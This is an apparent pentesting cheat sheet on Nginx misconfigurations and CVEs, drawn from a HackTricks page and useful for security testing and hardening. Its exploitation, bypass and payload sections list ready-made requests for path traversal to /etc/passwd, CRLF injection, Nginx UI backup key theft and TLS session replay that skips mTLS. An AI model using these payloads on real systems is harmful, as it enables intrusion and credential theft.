# Nginx misconfiguration & CVE attack surface

`network-services-pentesting/pentesting-web/nginx.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/nginx.md)

> Fingerprint Nginx and exploit its common config flaws (alias LFI, missing root location, CRLF via $uri, proxy_pass normalisation, merge_slashes, X-Accel, map default, access-rule return bypass) plus version-gated CVEs.

## Fire when you see (fingerprints)
- Response header `Server: nginx/<version>` (e.g. nginx/1.19.3)
- Alt-Svc: h3=":443" advertising HTTP/3/QUIC; UDP/443 QUIC handshake
- Config artifacts on disk: /etc/nginx/nginx.conf, modules-enabled/*.conf, load_module directives
- location blocks with alias (no trailing slash), try_files $uri$args, proxy_pass with trailing URI path
- proxy_set_header Upgrade/Connection forwarded (h2c), proxy_http_version 2 + proxy_set_body
- Nginx UI SPA admin panel (assets/index-<hash>.js containing const t="2.3.x")
- X-Accel-Redirect / X-Accel-* response headers honoured


## Detection
- Version/module fingerprint: nginx -V 2>&1 | grep -i http_v3 / --with-http_mp4_module; nginx -T for expanded config+includes
- Alias LFI probe: request /imgs../flag.txt against location /imgs {alias ...} (Acunetix: alias../ =>403, alias.../ =>404)
- Missing root location: GET /nginx.conf or /../file when only a sub-location is defined
- CRLF via $uri: http://host/%0d%0aDetectify:%20clrf injects a response header; black-box compare /%20X (any code) vs /%20H (400)
- Nginx variable/SSI disclosure: curl -H 'Referer: bar' http://host/foo$http_referer | grep foobar (HackerOne #370094)
- try_files $uri$args LFI: GET /?../../../../etc/passwd
- proxy_pass normalisation: curl /api/public%2F%2E%2E%2Fsecret vs /api/public/info, watch for different upstream route
- Access-rule return bypass: curl -i from disallowed IP to location with allow/deny + return/rewrite
- Static analyzers: gixy / gixy-ng / Gixy-Next, nginxpwner, ngxray


## Exploitation
- Alias LFI (location /imgs {alias /path/images/;}) => /imgs../etc/passwd escapes root
- Missing root location => GET /nginx.conf serves /etc/nginx/nginx.conf (configs, logs, htpasswd creds)
- try_files $uri$args => query string traversal reaches /etc/passwd
- CRLF/HTTP response splitting via $uri/$document_uri in return/add_header/proxy_pass
- Raw backend response reading: send invalid HTTP request so Nginx forwards it unmodified and returns raw backend headers/body (leaks proxy_hide_header secrets)
- proxy_pass path normalisation: GET /api/public%2F%2E%2E%2Fsecret normalised to /api/secret -> backend ACL bypass, cache confusion
- X-Accel-Redirect from upstream => internal redirect/path traversal (root /; X-Accel-Redirect: .env serves /.env)
- map directive without default => access undefined URI in /map-poc to bypass authorization
- h2c smuggling when Upgrade/Connection forwarded => tunnel to proxy_pass backend, reach denied /flag
- HTTP/2 upstream injection: proxy_http_version 2 + proxy_set_body from user input (CVE-2026-42926) => upstream request desync
- Nginx UI <2.3.3 unauth /api/backup => X-Backup-Security leaks AES-256-CBC key:iv => decrypt backup, dump users table, crack hashes (hashcat -m 3200)
- Access-rule return bypass: location /private/ {allow 127.0.0.1; deny all; return 200 'ok';} serves ok to remote (rewrite phase runs before access phase)
- mp4 module (CVE-2024-7347): crafted MP4 via pseudo-streaming crashes worker


## Escalation
- Config file read -> recover htpasswd/basic-auth creds, API tokens, upstream map
- Nginx UI backup leak -> decrypt -> app.ini/database.db/certs -> SQLite users table -> offline hash crack -> admin
- proxy_pass normalisation / h2c tunnel -> reach internal/admin-only routes behind the gateway
- memory-corruption chains (Rift/PoolSlip) -> heap overflow -> system() RCE in worker (build-specific, ASLR-dependent)


## Bypasses
- Unsafe path restriction (location = /admin {deny all}) bypassable per proxy-waf-protections-bypass page
- merge_slashes off exposes backend traversal the default on masked
- add_header in nested location replaces entire inherited set => silently drops parent CSP/HSTS (not with always; Nginx 1.29.3+ add_header_inherit merge)
- TLS session resumption (CVE-2025-23419): reuse TLS1.3 ticket from cert-free vhost on mTLS vhost sharing ssl_session_cache => skip client cert
- regex capture $1 from location ~ /docs/([^/])? vulnerable to space/CRLF; use $request_uri carefully (not universal fix)


## Payloads
```
/imgs../flag.txt (alias LFI)
GET /nginx.conf (missing root location)
GET /?../../../../../../../../etc/passwd (try_files $uri$args)
http://localhost/%0d%0aDetectify:%20clrf (CRLF)
curl -H 'Referer: bar' http://localhost/foo$http_referer (variable/SSI disclosure)
GET /api/public%2F%2E%2E%2Fsecret (proxy_pass normalisation)
upstream header X-Accel-Redirect: .env
curl -s -D headers.txt -o backup.zip http://admin/api/backup ; grep X-Backup-Security (Nginx UI)
openssl s_client -connect public:443 -sess_out t.pem ; openssl s_client -connect admin:443 -sess_in t.pem (CVE-2025-23419)
```


## Tools
- gixy / gixy-ng / Gixy-Next
- nginxpwner
- ngxray
- quiche-client / nghttp3 (QUIC fuzzing)
- openssl s_client (session resumption replay)
- hashcat
- sqlite3
- rg (ripgrep for config directives)
- ffuf/curl


## Notes
- $request_uri preserves original path but is not a universal CRLF fix; reject CR/LF and ambiguous encodings
- Memory-corruption CVEs (Rift/PoolSlip/QPACK UAF) need matching build+modules+reachable directive; public PoCs often degrade RCE to worker crash under real ASLR
- QUIC CVEs 2024-31079/32760/34161/35200 affect 1.25.0-1.25.5 & 1.26.0 (fixed 1.27.0/1.26.1); CVE-2024-34161 leak needs MTU>4096
- Rapid Reset (CVE-2023-44487) worsens when keepalive_requests/http2_max_concurrent_streams raised above defaults (128/1000)
- mp4 module not built by default; triage nginx -V | grep --with-http_mp4_module and rg '^\s*mp4\s*;'
- Detectify vulnerable-nginx Docker repo exists for practice


## Related
- pentesting-web/proxy-waf-protections-bypass
- pentesting-web/h2c-smuggling
- pentesting-web/http-request-smuggling/request-smuggling-in-http-2-downgrades
- pentesting-web/http2-protocol-dos
- pentesting-web/file-upload (uploaded Nginx include reloaded at runtime)
- pentesting-web/web-vulnerabilities-methodology
- binary-exploitation/libc-heap/heap-overflow
- binary-exploitation/libc-heap/use-after-free

